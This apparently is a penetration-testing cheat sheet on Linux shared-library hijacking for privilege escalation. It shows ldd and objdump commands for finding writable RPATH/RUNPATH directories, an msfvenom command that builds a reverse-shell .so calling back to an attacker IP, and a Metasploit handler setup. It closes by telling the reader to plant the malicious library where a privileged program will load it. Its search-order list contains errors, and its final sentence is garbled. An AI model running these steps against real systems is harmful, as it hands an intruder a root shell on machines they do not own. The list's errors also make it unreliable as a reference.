The shared object search order on Linux is:
1. Any directories specified by `-rpath-link` options (RPATH)
2. Any directories specified by `-rpath` options (RPATH)
3. Check `LD_RUN_PATH` and `LD_LIBRARY_PATH`
4. Directories defined in the `DT_RUNPATH` environment variable then `DT_RPATH`
5. Default lib directories `/lib`  and `/usr/lib`, 
6. Directories defined in `/etc/ld.so.conf`

Do exploit use the code Injection by shared library loading attack we need to:
1. Determine the shared objects loaded by an executable
2. Determine if the app was compiled with the `RPATH` or `RUNPATH` options and see if we can write to to those directories

Determine shared object libraries used by a program using `ldd`:
Usage: 
``` bash
ldd <absolute file path>
```

Determine RPATH and RUNPATH options using objdump:
``` bash
objdump -x <program_location> | grep RPATH
objdump -x <program_location> | grep RUNPATH
```

Once you have determined a hijackable library location, generate your backdoor .so file using msfvenom:
``` bash
msfvenom -a x64 -p linux/x64/shell_reverse_tcp LHOST=<attacker_IP> LPORT=<attacker_port> -f elf-so -o <vuln_library_name>.so
```

Before executing, you will need to start a multihandler listener:
``` bash
msfconsole
use exploit/multi/handler
set payload linux/x64/shell_reverse_tcp
set LHOST <attacker_IP>
set LPORT <attacker_port>
exploit -j
```

Move your malicious .so file then wait for the vulnerable file to the hijackable location then arrange for the program to be run with higher privileges